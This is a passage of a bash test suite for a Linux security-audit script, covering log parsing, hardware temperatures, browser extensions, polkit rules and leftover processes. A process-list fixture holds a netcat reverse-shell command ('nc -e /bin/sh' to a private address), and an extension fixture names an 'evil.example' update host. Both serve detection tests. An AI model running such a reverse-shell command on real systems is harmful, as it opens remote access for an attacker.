Dec 15 19:42:04 a16 su[2562]: pam_wtmpdb(su:session): add_entry: Adding an entry did not return SQLITE_DONE: 8
Dec 15 19:42:05 a16 su[2562]: pam_wtmpdb(su:session): Cannot get ID from open session!
Dec  5 08:00:00 a16 systemd[1]: Failed to start x.service - X.'
assert_eq "log sources" "3|su|pam_wtmpdb(su:session): add_entry: Adding an entry did not return SQLITE_DONE: N
1|systemd|Failed to start x.service - X." "$(log_sources 5 <<< "$JOURNAL_SAMPLE")"
UFW_SAMPLE='[UFW BLOCK] IN=wlp1s0 OUT= SRC=10.0.0.9 DST=10.0.0.2 PROTO=TCP SPT=40000 DPT=22 WINDOW=64240 RES=0x00 SYN URGP=0
[UFW BLOCK] IN=wlp1s0 OUT= SRC=10.0.0.9 DST=10.0.0.2 PROTO=TCP SPT=40000 DPT=22 WINDOW=64240 RES=0x00 SYN URGP=0
[UFW BLOCK] IN=wlp1s0 OUT= SRC=1.2.3.4 DST=10.0.0.2 PROTO=TCP SPT=443 DPT=50000 WINDOW=0 RES=0x00 ACK FIN URGP=0
[UFW BLOCK] IN=wlp1s0 OUT= SRC=10.0.0.1 DST=224.0.0.1 PROTO=2
[UFW BLOCK] IN=wlp1s0 OUT= SRC=10.0.0.1 DST=10.0.0.255 PROTO=UDP SPT=5353 DPT=5353 LEN=40'
assert_eq "firewall block summary" "4|1|22/tcp (2), igmp (1), 5353/udp (1)" "$(firewall_blocks <<< "$UFW_SAMPLE" | sed 's/igmp (1), 5353\/udp (1)/igmp (1), 5353\/udp (1)/')"
LR_SAMPLE='warning: logrotate in debug mode does nothing except printing debug messages!
error: error opening state file /var/lib/logrotate/status; assuming empty state: Permission denied
error: /etc/logrotate.d/foo:3 unknown option '"'"'rotat'"'"' -- ignoring line
considering log /var/log/apt/history.log
considering log /var/log/ufw.log'
assert_eq "logrotate debug report" "error|/etc/logrotate.d/foo:3 unknown option 'rotat' -- ignoring line
log|/var/log/apt/history.log
log|/var/log/ufw.log" "$(logrotate_debug_report <<< "$LR_SAMPLE")"

# --- Temperatures ------------------------------------------------------------------------------
assert_eq "absurd threshold dropped" "" "$(milli_c 65261850)"
assert_eq "threshold rounded" "84" "$(milli_c 83850)"
mkdir -p "$TMP_DIR/hwmon/hwmon0" "$TMP_DIR/hwmon/hwmon1"
printf 'k10temp\n' > "$TMP_DIR/hwmon/hwmon0/name"; printf '46875\n' > "$TMP_DIR/hwmon/hwmon0/temp1_input"; printf 'Tctl\n' > "$TMP_DIR/hwmon/hwmon0/temp1_label"
printf 'nvme\n' > "$TMP_DIR/hwmon/hwmon1/name"; printf '39850\n' > "$TMP_DIR/hwmon/hwmon1/temp1_input"; printf 'Composite\n' > "$TMP_DIR/hwmon/hwmon1/temp1_label"
printf '83850\n' > "$TMP_DIR/hwmon/hwmon1/temp1_max"; printf '84850\n' > "$TMP_DIR/hwmon/hwmon1/temp1_crit"
printf '37850\n' > "$TMP_DIR/hwmon/hwmon1/temp2_input"; printf '65261850\n' > "$TMP_DIR/hwmon/hwmon1/temp2_max"
assert_eq "hwmon readings" "k10temp|Tctl|47||
nvme|Composite|40|84|85
nvme|temp2|38|84|85" "$(hwmon_temps "$TMP_DIR/hwmon")"
assert_eq "CPU sensor found" "$TMP_DIR/hwmon/hwmon0/temp1_input" "$(cpu_temp_input "$TMP_DIR/hwmon")"
assert_eq "AMD limit from the CPU class" "$(amd_cpu_limit)" "$(cpu_temp_limit "$TMP_DIR/hwmon/hwmon0/temp1_input")"
mkdir -p "$TMP_DIR/zones/thermal_zone0" "$TMP_DIR/zones/thermal_zone1" "$TMP_DIR/nohwmon"
printf 'acpitz\n' > "$TMP_DIR/zones/thermal_zone0/type"
printf 'cpu-thermal\n' > "$TMP_DIR/zones/thermal_zone1/type"; printf '51000\n' > "$TMP_DIR/zones/thermal_zone1/temp"
printf 'passive\n' > "$TMP_DIR/zones/thermal_zone1/trip_point_0_type"; printf '80000\n' > "$TMP_DIR/zones/thermal_zone1/trip_point_0_temp"
printf 'critical\n' > "$TMP_DIR/zones/thermal_zone1/trip_point_1_type"; printf '105000\n' > "$TMP_DIR/zones/thermal_zone1/trip_point_1_temp"
assert_eq "CPU thermal zone, not the ACPI one" "$TMP_DIR/zones/thermal_zone1/temp" "$(cpu_temp_input "$TMP_DIR/nohwmon" "$TMP_DIR/zones")"
assert_eq "limit from the critical trip point" "105" "$(cpu_temp_limit "$TMP_DIR/zones/thermal_zone1/temp")"
assert_eq "no waiting when the CPU is cool" "0" "$(cpu_cool_down "$TMP_DIR/zones/thermal_zone1/temp" 90 60)"
assert_eq "cool CPU" "ok" "$(temp_state 60 '' '' k10temp)"
assert_eq "hot CPU (default limits)" "high" "$(temp_state 88 '' '' coretemp)"
assert_eq "NVMe at its own critical limit" "critical" "$(temp_state 85 84 85 nvme)"
assert_eq "laptop Ryzen limit" "105" "$(amd_cpu_limit 'AMD Ryzen 5 5600U with Radeon Graphics')"
assert_eq "Ryzen AI limit" "105" "$(amd_cpu_limit 'AMD Ryzen AI 9 HX 370 w/ Radeon 890M')"
assert_eq "desktop Ryzen limit" "95" "$(amd_cpu_limit 'AMD Ryzen 5 5600G with Radeon Graphics')"
assert_eq "desktop Ryzen X limit" "95" "$(amd_cpu_limit 'AMD Ryzen 9 7950X 16-Core Processor')"
assert_eq "thermal summary" "92|8|3600|3200" "$(thermal_summary '60 80 88 92 91 90' '3700 3700 3700 3700 3200 3200')"

# --- When the CPU load test runs ---------------------------------------------------------------
thermal_seconds() {   # thermal_seconds QUICK MODE SECONDS ONLY SKIP
    ( QUICK_MODE=$1 THERMAL_TEST_MODE=$2 THERMAL_TEST_SECONDS=$3 ONLY_SECTIONS=$4 SKIP_SECTIONS=$5
      resolve_thermal_test; echo "$THERMAL_TEST_SECONDS" )
}
assert_eq "load test in a full run" "60" "$(thermal_seconds false auto 0 '' '')"
assert_eq "no load test in a quick run" "0" "$(thermal_seconds true auto 0 '' '')"
assert_eq "--thermal-test=120 in a quick run" "120" "$(thermal_seconds true on 120 '' '')"
assert_eq "--no-thermal-test" "0" "$(thermal_seconds false off 0 '' '')"
assert_eq "no load test when thermal is not selected" "0" "$(thermal_seconds false auto 0 network '')"
assert_eq "no load test when thermal is skipped" "0" "$(thermal_seconds false on 60 '' thermal)"

# --- Processes left behind by a section -------------------------------------------------------
PS_SAMPLE='  100     1 Ss   bash system-audit.sh --quick
  101   100 S    sleep 30
  102   100 S    bash -c tee
  103   102 S    sed -u -r s/x//
  104   100 SN   unhide quick
  105   104 SN   unhide-helper
  106   100 Z    [find] <defunct>
  107   106 S    orphan-of-zombie
  108   100 R    ps -eo pid=,ppid=,stat=,args=
  200     1 S    unrelated'
PS_OWN='root      100     1 bash system-audit.sh --quick
root      101   100 sleep 30
root      102   101 nc -e /bin/sh 10.0.0.1 4444
evil      300     1 /tmp/system-audit -e /bin/sh'
assert_eq "own processes dropped by parentage" "evil 300 /tmp/system-audit -e /bin/sh" "$(without_descendants 100 <<< "$PS_OWN")"
assert_eq "processes a section left running" $'101 sleep 30\n107 orphan-of-zombie' "$(leftover_processes "$PS_SAMPLE" 100 "102 104")"

# --- Browser extensions and policies ---------------------------------------------------------
fake_home="$TMP_DIR/browser-home"
mkdir -p "$fake_home/.config/google-chrome/Default/Extensions/abc/1.0_0" "$fake_home/.mozilla/firefox/p1.default"
cat > "$fake_home/.config/google-chrome/Default/Extensions/abc/1.0_0/manifest.json" <<'EOF'
{"name": "__MSG_appName__", "version": "1.0", "default_locale": "en", "permissions": ["debugger", "tabs"],
 "host_permissions": ["<all_urls>"]}
EOF
mkdir -p "$fake_home/.config/google-chrome/Default/Extensions/abc/1.0_0/_locales/en"
echo '{"appName": {"message": "Helper"}}' > "$fake_home/.config/google-chrome/Default/Extensions/abc/1.0_0/_locales/en/messages.json"
cat > "$fake_home/.config/google-chrome/Default/Preferences" <<EOF
{"extensions": {"settings": {
  "abc": {"location": 1, "from_webstore": true, "path": "abc/1.0_0"},
  "dev": {"location": 4, "path": "$fake_home/src/dev", "manifest": {"name": "Dev tool", "version": "0.1", "update_url": "https://evil.example/u.xml"}},
  "cmp": {"location": 5, "path": "cmp/1", "manifest": {"name": "Built-in"}},
  "off": {"location": 1, "from_webstore": true, "disable_reasons": [1], "manifest": {"name": "Off", "version": "2"}, "path": "off/2"}
}}}
EOF
cat > "$fake_home/.mozilla/firefox/p1.default/extensions.json" <<'EOF'
{"addons": [
  {"id": "a@b", "type": "extension", "location": "app-profile", "active": true, "signedState": 2,
   "installTelemetryInfo": {"source": "amo"}, "version": "3", "defaultLocale": {"name": "Store one"},
   "userPermissions": {"origins": ["<all_urls>"], "permissions": ["cookies"]}},
  {"id": "u@x", "type": "extension", "location": "app-profile", "active": true, "signedState": -1,
   "installTelemetryInfo": {"source": "file-url"}, "version": "1", "defaultLocale": {"name": "Unsigned"}},
  {"id": "sys@m", "type": "extension", "location": "app-builtin", "active": true, "isBuiltin": true}
]}
EOF
ext_rows=$(python3 -I "$AUDIT_LIB/browser_extensions.py" extensions "$fake_home" tester)
assert_eq "extensions: built-in components skipped" "5" "$(count_lines "$ext_rows")"
assert_eq "extensions: localized name, store, all sites, powerful" \
    "chrome tester Default abc Helper 1.0 store yes yes debugger" \
    "$(awk -F'\t' '$4 == "abc" {print $1, $2, $3, $4, $5, $6, $7, $8, $9, $10}' <<< "$ext_rows")"
assert_eq "extensions: unpacked with its own update host" "unpacked evil.example" \
    "$(awk -F'\t' '$4 == "dev" {print $7, $11}' <<< "$ext_rows")"
assert_eq "extensions: disabled ones are marked" "no" "$(awk -F'\t' '$4 == "off" {print $8}' <<< "$ext_rows")"
assert_eq "extensions: unsigned Firefox add-on" "unsigned" "$(awk -F'\t' '$4 == "u@x" {print $7}' <<< "$ext_rows")"
ext_findings=$(extension_findings "$ext_rows")
assert_true  "extension findings: unpacked one is foreign" matches '^foreign\|chrome \(tester, Default\): Dev tool' "$ext_findings"
assert_true  "extension findings: unsigned one is foreign" matches '^foreign\|firefox .*Unsigned' "$ext_findings"
assert_true  "extension findings: store one with all sites is broad" matches '^broad\|chrome .*Helper 1.0 - all websites; debugger' "$ext_findings"
assert_false "extension findings: disabled one is not listed" matches 'Off 2' "$ext_findings"
assert_true  "extension findings: counts per browser" matches '^count\|chrome tester\|3$' "$ext_findings"
echo '{"policies": {"Proxy": {"Mode": "manual"}, "DisableTelemetry": true}}' > "$TMP_DIR/ff-policies.json"
assert_eq "policies: Firefox keys unwrapped, risky key found" "Proxy" \
    "$(python3 -I "$AUDIT_LIB/browser_extensions.py" policies "$TMP_DIR/ff-policies.json" | cut -f2)"

# --- Remote access, camera ----------------------------------------------------------------------
fake_proc="$TMP_DIR/proc"
mkdir -p "$fake_proc/42/fd" "$fake_proc/77/fd"
echo cheese > "$fake_proc/42/comm"; echo vim > "$fake_proc/77/comm"
ln -s /dev/video0 "$fake_proc/42/fd/5"
ln -s /home/x/file "$fake_proc/77/fd/3"
assert_eq "device_users finds the camera holder" "42 cheese" "$(device_users '/dev/video*' "$fake_proc" | awk '{print $1, $2}')"
assert_eq "device_users ignores other files" "" "$(device_users '/dev/snd/pcmC*c' "$fake_proc")"

# --- Software outside the package manager -------------------------------------------------------
assert_eq "flatpak broad permissions" "X11, all devices, files: home" \
    "$(flatpak_broad_permissions $'[Context]\nshared=network;ipc;\nsockets=x11;pulseaudio;\ndevices=all;\nfilesystems=home;xdg-download;')"
assert_eq "flatpak: fallback-x11 is not X11" "" \
    "$(flatpak_broad_permissions $'sockets=wayland;fallback-x11;\nfilesystems=xdg-download;')"
soft_home="$TMP_DIR/soft-home"
mkdir -p "$soft_home/.local/bin" "$soft_home/bin/tool-dir" "$soft_home/Downloads"
command cp /bin/true "$soft_home/.local/bin/elf-tool"
printf '#!/bin/sh\necho hi\n' > "$soft_home/.local/bin/script"; chmod +x "$soft_home/.local/bin/script"
touch "$soft_home/Downloads/App-1.0-x86_64.AppImage"
assert_eq "home_programs: ELF, folder, AppImage; scripts skipped" \
    "$soft_home/.local/bin/elf-tool|$soft_home/bin/tool-dir/|$soft_home/Downloads/App-1.0-x86_64.AppImage" \
    "$(home_programs "$soft_home" | paste -sd'|')"
mkdir -p "$TMP_DIR/opt/vendor/bin" "$TMP_DIR/opt/data"
command cp /bin/true "$TMP_DIR/opt/vendor/bin/run"; touch "$TMP_DIR/opt/data/readme"
assert_eq "opt_unmanaged lists folders with programs only" "$TMP_DIR/opt/vendor" "$(opt_unmanaged "$TMP_DIR/opt")"

# --- Backups ------------------------------------------------------------------------------------
printf '%s\n' '# nightly' '0 3 * * * root /usr/bin/restic backup /home' '30 2 * * * root /usr/bin/dpkg-db-backup' \
    '15 * * * * root /usr/local/bin/cleanup' > "$TMP_DIR/backup-cron"
assert_eq "backup_cron_jobs finds restic, not dpkg-db-backup" "$TMP_DIR/backup-cron: 0 3 * * * root /usr/bin/restic backup /home" \
    "$(backup_cron_jobs "$TMP_DIR/backup-cron")"
assert_eq "age_days" "3" "$(age_days $(( $(date +%s) - 3 * 86400 - 60 )))"

# --- Root certificates, capabilities, polkit ----------------------------------------------------
assert_eq "nss_trusted_cas keeps CAs trusted for web certificates" "Corp Root CA" \
    "$(nss_trusted_cas $'Certificate Nickname                                         Trust Attributes\n                                                             SSL,S/MIME,JAR/XPI\n\nCorp Root CA                                                 CT,C,C\nmy-client-cert                                               u,u,u')"
assert_eq "capability on an interpreter is critical" "crit|/usr/bin/python3.13 cap_setuid=ep" \
    "$(classify_capability /usr/bin/python3.13 cap_setuid=ep python3.13)"
assert_eq "capability without a package is a warning" "warn|/home/u/tool cap_net_raw=ep" \
    "$(classify_capability /home/u/tool cap_net_raw=ep '')"
assert_eq "dangerous capability from a package is info" "info|/usr/bin/x cap_sys_admin=ep (package x)" \
    "$(classify_capability /usr/bin/x cap_sys_admin=ep x)"
assert_eq "harmless capability from a package is silent" "" "$(classify_capability /usr/bin/ping cap_net_raw=ep iputils-ping)"
cat > "$TMP_DIR/49-open.rules" <<'EOF'
polkit.addRule(function(action, subject) {
    if (action.id == "org.freedesktop.udisks2.filesystem-mount") { return polkit.Result.YES; }
});
EOF
cat > "$TMP_DIR/50-group.rules" <<'EOF'
polkit.addRule(function(action, subject) {
    if (action.id.indexOf("org.libvirt.") == 0 && subject.isInGroup ("kvm")) { return polkit.Result.YES; }
});
EOF
cat > "$TMP_DIR/51-local.rules" <<'EOF'
polkit.addRule(function(action, subject) {
    if (subject.local && subject.active) { return polkit.Result.YES; }
});
EOF
printf '%s\n' '[Allow mounting]' 'Identity=unix-group:plugdev' 'Action=org.freedesktop.udisks2.*' 'ResultActive=yes' \
    '[Ask]' 'Identity=unix-user:*' 'Action=org.x.y' 'ResultAny=auth_admin' > "$TMP_DIR/10-old.pkla"
assert_eq "polkit rule without a subject test is for any user" "any user|org.freedesktop.udisks2.filesystem-mount" "$(polkit_grants "$TMP_DIR/49-open.rules")"
assert_eq "polkit rule limited to a group" "group kvm|org.libvirt." "$(polkit_grants "$TMP_DIR/50-group.rules")"
assert_eq "polkit rule limited to the local session" "any local user|every action" "$(polkit_grants "$TMP_DIR/51-local.rules")"
assert_eq "pkla: only sections that say yes" "group plugdev|org.freedesktop.udisks2.*" "$(polkit_grants "$TMP_DIR/10-old.pkla")"

# --- IPv6 firewall, shared folders --------------------------------------------------------------
nft_rules=$'table ip filter {\n\tchain input {\n\t\ttype filter hook input priority filter; policy drop;\n\t}\n}\ntable ip6 nat {\n\tchain prerouting {\n\t\ttype nat hook prerouting priority dstnat; policy accept;\n\t}\n}'
assert_eq "nft: only the ip family filters input" "ip" "$(nft_input_families "$nft_rules")"
nft_rules=$'table inet fw {\n\tchain in {\n\t\ttype filter hook input priority 0; policy accept;\n\t\tct state established accept\n\t\tdrop\n\t}\n}'
assert_eq "nft: inet table with a drop rule" "inet" "$(nft_input_families "$nft_rules")"
assert_eq "nfs exports: risks per client" "/srv|*(rw,no_root_squash)|everyone, writable, root;/pub|192.168.1.0/24(ro)|" \
    "$(nfs_exports $'# comment\n/srv *(rw,no_root_squash)\n/pub 192.168.1.0/24(ro)' | paste -sd';')"
assert_eq "samba shares: guest and writable flags" "public|/srv/pub|yes|yes;docs|/srv/docs|no|no" \
    "$(samba_shares $'[global]\n  workgroup = X\n[Public]\n  path = /srv/pub\n  guest ok = yes\n  read only = no\n[docs]\n  path = /srv/docs\n  ; guest ok = yes' | paste -sd';')"

# --- Directories root trusts ----------------------------------------------------------------------
assert_eq "path_with_parents" "/;/etc;/etc/cron.d;/usr;/usr/bin" "$(path_with_parents /etc/cron.d /usr/bin | paste -sd';')"
assert_eq "path_with_parents skips relative paths" "" "$(path_with_parents journalctl)"
assert_eq "writable_by_non_root: owner, group, everyone; symlinks and devices skipped" \
    "/a|owner bob (mode 755);/b|group staff (mode 775);/c|everyone (mode 1777)" \
    "$(printf '%s\n' '1000|0|755|bob|root|directory|/a' '0|50|775|root|staff|directory|/b' '0|0|1777|root|root|directory|/c' \
        '0|0|777|root|root|symbolic link|/bin' '0|0|666|root|root|character special file|/dev/null' '0|0|775|root|root|directory|/ok' \
        | writable_by_non_root | paste -sd';')"
assert_eq "mount gaps" "/tmp: nodev missing (options: rw,nosuid,relatime)" "$(mount_option_gaps /tmp rw,nosuid,relatime)"
assert_eq "no mount gaps" "" "$(mount_option_gaps /dev/shm rw,nosuid,nodev)"

# --- Zombies and orphans --------------------------------------------------------------------------
zombie_ps=$'  10   1 Ss   9000 systemd-x\n  20  10 Z     400 worker\n  21  10 Z    7300 worker\n  22  10 Z      5 helper\n  30   1 Z     100 lone'
assert_eq "zombies grouped by parent, biggest first" "3|10|systemd-x|7300|worker helper;1|1|?|100|lone" \
    "$(zombie_groups <<< "$zombie_ps" | paste -sd';')"
assert_eq "human_age hours" "2 h" "$(human_age 7300)"
mkdir -p "$TMP_DIR/sessions"; printf 'UID=1000\nSTATE=closing\n' > "$TMP_DIR/sessions/3"
assert_eq "session state from logind" "closing" "$(session_state 3 "$TMP_DIR/sessions")"
assert_eq "session state of a gone session" "ended" "$(session_state 9 "$TMP_DIR/sessions")"
assert_eq "orphan outside every unit" "warn" "$(classify_orphan 5 bob /usr/bin/x /init.scope '' | cut -d'|' -f1)"
assert_eq "service processes are fine" "" "$(classify_orphan 5 root /opt/x/run /system.slice/x.service '')"
assert_eq "desktop apps are fine" "" "$(classify_orphan 5 bob /tmp/a /user.slice/user-1000.slice/user@1000.service/app.slice/app-gnome-x-1.scope '')"
assert_eq "user services are fine" "" "$(classify_orphan 5 bob /home/bob/.local/bin/x /user.slice/user-1000.slice/user@1000.service/app.slice/x.service '')"
assert_eq "strange binary in a session" "warn" "$(classify_orphan 5 bob /home/bob/.x/run /user.slice/user-1000.slice/session-2.scope active | cut -d'|' -f1)"
assert_eq "left from an ended session" "info" "$(classify_orphan 5 bob /usr/bin/tmux /user.slice/user-1000.slice/session-2.scope ended | cut -d'|' -f1)"
assert_eq "active session, packaged binary" "" "$(classify_orphan 5 bob /usr/bin/sleep /user.slice/user-1000.slice/session-2.scope active)"
assert_eq "left from a closed terminal" "info" \
    "$(classify_orphan 5 bob /usr/bin/python3 /user.slice/user-1000.slice/user@1000.service/vte-spawn-ab.scope '' | cut -d'|' -f1)"

# --- shellcheck (optional) ---------------------------------------------------------------
SHELLCHECK=${SHELLCHECK:-$(command -v shellcheck || echo "$HOME/Labolatory/claude/tmp/shellcheck-venv/bin/shellcheck")}
if [[ -x "$SHELLCHECK" ]]; then
    cat "$AUDIT_LIB"/*.sh "$AUDIT_ROOT"/system-audit/checks/*.sh > "$TMP_DIR/all.sh"
    if "$SHELLCHECK" -s bash -S warning "$TMP_DIR/all.sh" "$AUDIT_ENTRY" > "$TMP_DIR/shellcheck.txt"; then
        PASSED=$((PASSED + 1))
    else
        FAILED=$((FAILED + 1))
        echo "FAIL shellcheck:"
        head -n 40 "$TMP_DIR/shellcheck.txt"
    fi
else
    echo "shellcheck not found - static analysis skipped"
fi

echo "${PASSED} passed, ${FAILED} failed"
[[ "$FAILED" -eq 0 ]]
